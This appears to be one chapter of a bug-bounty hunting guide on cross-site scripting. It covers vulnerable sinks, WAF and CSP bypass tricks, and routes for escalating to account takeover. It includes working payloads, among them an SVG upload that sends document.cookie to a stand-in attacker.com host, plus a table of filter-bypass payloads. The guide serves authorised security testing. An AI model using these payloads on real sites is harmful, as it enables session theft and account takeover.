# ⚡ XSS — Cross-Site Scripting

Still the most common web vulnerability. The modern game is WAF bypass, framework-specific sinks, and CSP evasion.
Pays $500–$20,000. Self-XSS = $0. XSS → ATO with cookie/token theft = $5K+. Microsoft paid $912K in XSS bounties in one year.

## Triggers — What to Look For

- **User input reflected in HTML** without context-aware encoding (check View Source, not just rendered page)
- **React's `dangerouslySetInnerHTML`** or Angular's `bypassSecurityTrustHtml` — framework escape hatches
- **DOM sinks**: `innerHTML`, `document.write`, `eval()`, `setTimeout(string)`, `location.href = userInput`
- **JSON-LD / structured data blocks** — frameworks inject user data into `<script type="application/ld+json">` without escaping
- **File upload with HTML/SVG** — uploaded SVG files served with `Content-Type: image/svg+xml` execute inline scripts
- **Third-party widget embeds** — JSONP callbacks, postMessage handlers without origin checks

## Mind Training — Patterns from Real Bugs

1. **"WAF has a body size limit — exceed it and your payload sails through unscanned"**
   → Jorge Cerezo (2023), Multiple Programs: Most WAFs stop inspecting request bodies after 8KB–128KB. Pad the body with junk data before the payload. The WAF sees "clean" data, the app processes the full body including the payload at the end.

2. **"React doesn't protect you inside JSON-LD script blocks"**
   → Priyansh (2024), Major SaaS Program: User-controlled product names were injected into a `<script type="application/ld+json">` block. React's JSX escaping doesn't apply to raw script blocks — closing the JSON string and script tag gave full XSS.

3. **"DOM clobbering bypasses DOMPurify when named elements shadow global properties"**
   → Researcher Community (2023): Creating an `<img name="x">` element makes `window.x` point to that DOM element instead of the expected JavaScript variable. If sanitized HTML is later processed by JS that reads `window.x`, the clobbered value executes.

4. **"Self-XSS is worthless alone, but Self-XSS + Login CSRF = stored XSS on victim"**
   → Multiple Programs (2020–2023): If you can force-login a victim to YOUR account (login CSRF), and YOUR account has self-XSS in profile/settings, the victim renders your stored payload in their browser session. Turns $0 into $2K+.

5. **"Cookie bomb + OAuth = session fixation to token theft"**
   → Security Research (2022): Overflow the victim's cookie jar with large cookies on a subdomain, forcing the OAuth flow to fail and fall back to a predictable state parameter. Steal the OAuth token via the weakened flow.

6. **"iframe srcdoc bypasses CSP frame-src because it's same-origin"**
   → Multiple Programs (2023): CSP blocks inline scripts and restricts frame-src. But `<iframe srcdoc="...">` creates a same-origin frame that inherits the parent's CSP — except some browsers treat srcdoc as a special case and don't enforce it.

7. **"window.name persists across navigations — it's a cross-origin data channel"**
   → Advanced Researchers (2021): Set `window.name` on attacker page, navigate to target page. If target reads `window.name` and uses it in a DOM sink, you have XSS. The value survives cross-origin navigation.

8. **"JSONP callbacks are XSS if the Content-Type isn't locked to application/json"**
   → Multiple Programs (2019–2023): Endpoints like `/api/data?callback=attackerFunction` that serve `attackerFunction({...})` with `Content-Type: application/javascript`. If the callback parameter isn't strictly validated, inject arbitrary JS.

9. **"Meta refresh + data URI can bypass CSP in older browsers"**
   → Researcher Community (2022): `<meta http-equiv="refresh" content="0;url=data:text/html,...">` bypasses some CSP configurations because meta refresh isn't covered by script-src or default-src directives.

10. **"CDN-origin XSS + localStorage = persistent token theft across sessions"**
    → Major Programs (2022–2024): XSS on the CDN origin (e.g., `assets.target.com` serving user content) that shares localStorage with the main app. Steal JWT/session tokens from localStorage — persists until the token expires, not just the session.

11. **"SVG uploads are the Trojan Horse — they execute JS in the browser"**
    → pretalx CVE-2026-41241, CVSS 8.7: SVG file upload feature served files with original content type. Crafted SVG with embedded event handlers executed JavaScript when any user viewed the uploaded "image."


## If You See X -> Test for Y Patterns

| If you see... | Test for... | Real report reference |
|:---|:---|:---|
| User input in `<script>` blocks | Break out of JS string context with `</script>` | Priyansh (2024), Major SaaS |
| `dangerouslySetInnerHTML` (React) | Inject `<img src=x onerror=...>` | React docs, found in production |
| `bypassSecurityTrustHtml` (Angular) | Inject raw HTML with event handlers | Multiple Angular apps (2023) |
| `innerHTML` or `document.write` in JS | DOM-based XSS via location.hash | PortSwigger research |
| JSONP endpoint with callback param | Change callback to arbitrary JS execution | Multiple (2019-2023) |
| SVG file upload | Embed `<script>` or event handlers in SVG | CVE-2026-41241, CVSS 8.7 |
| postMessage handler without origin check | Send crafted postMessage from iframe | Multiple programs (2022) |
| WAF blocking `<script>` tags | Use HTML5 event handlers on non-script tags | Jorge Cerezo (2023) |
| Meta refresh tag allowed | `<meta http-equiv="refresh" content="0;url=data:text/html,...">` | CSP bypass research |
| Content-Type: application/json endpoint | Try `callback=alert(1)` JSONP injection | Multiple programs |

## Real-World Attack Flow: Stored XSS to ATO

```
Step 1: Upload SVG avatar with XSS payload
Request:  POST /api/profile/avatar
Content-Type: image/svg+xml
<svg xmlns="http://www.w3.org/2000/svg">
  <script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
</svg>

Step 2: XSS fires when any user views attacker's profile
Victim visits: GET /profile/attacker
Browser executes: fetch('https://attacker.com/steal?c=session=abc123')

Step 3: Attacker receives victim's session cookie
Attacker uses stolen cookie to impersonate victim -> full ATO
```

## Bypass Techniques

| Technique | Payload | Why it works |
|:---|:---|:---|
| WAF body size padding | Pad body with 100KB before payload | WAF stops inspecting after size limit |
| Unicode normalization | Fullwidth chars `＜ｓｃｒｉｐｔ` | WAF misses unicode variants |
| Template literal | `` <script>`{alert(1)}`</script> `` | Bypasses filters for `()` |
| SVG/foreignObject | `<svg><foreignObject><body onload=alert(1)>` | Sanitizers miss HTML-in-SVG transition |
| Mutation XSS | `<noscript><p title="</noscript><img src=x onerror=alert(1)>">` | Parser differential |
| DOM clobbering | `<img name="x"><script>window.x.constructor.prototype.y=1</script>` | Overwrites global variables |
| Cookie bomb + redirect | Set 200+ cookies on subdomain | Session fixation via cookie overflow |
| Iframe srcdoc | `<iframe srcdoc="<script>alert(1)</script>">` | srcdoc treated as same-origin |

## Validation Checklist

- [ ] **Proof of execution**: Show `document.domain` or `document.cookie` in an alert/console, not just reflected HTML
- [ ] **Victim interaction**: Document exactly what the victim must do (click a link, view a page, open a message)
- [ ] **CSP bypass**: If CSP exists, confirm your payload executes despite it — or document the CSP bypass technique
- [ ] **Impact beyond alert()**: Demonstrate cookie theft, session hijacking, or action-on-behalf-of-victim
- [ ] **Not self-only**: Prove another user is affected — two-browser test with victim session

## Escalation Paths

- **Reflected XSS → Stored XSS**: If you can store the payload (profile, comment, filename), it fires without victim clicking a link
- **XSS → ATO**: Steal session cookies (if no HttpOnly) or localStorage JWTs. Turns $500 into $5K+
- **XSS → Admin takeover**: If XSS fires in admin panel context, exfil admin tokens or create new admin accounts via the DOM
- **Self-XSS → Impactful**: Chain with Login CSRF, clickjacking, or postMessage to trigger the self-XSS in victim's session
- **XSS + CSRF**: Use XSS to bypass CSRF protections — read the anti-CSRF token from the page and submit forms on behalf of the victim

## NEXT — Related Classes for Chaining

- **→ [05-ato.md](05-ato.md)**: XSS is the #2 ATO entry point after IDOR — steal tokens, change emails, add SSH keys
- **→ [02-ssrf.md](02-ssrf.md)**: XSS on trusted subdomains can chain into SSRF via CloudFront/CDN trust relationships
- **→ [06-business-logic.md](06-business-logic.md)**: XSS in payment/checkout flows can modify prices, redirect payments, or steal card data
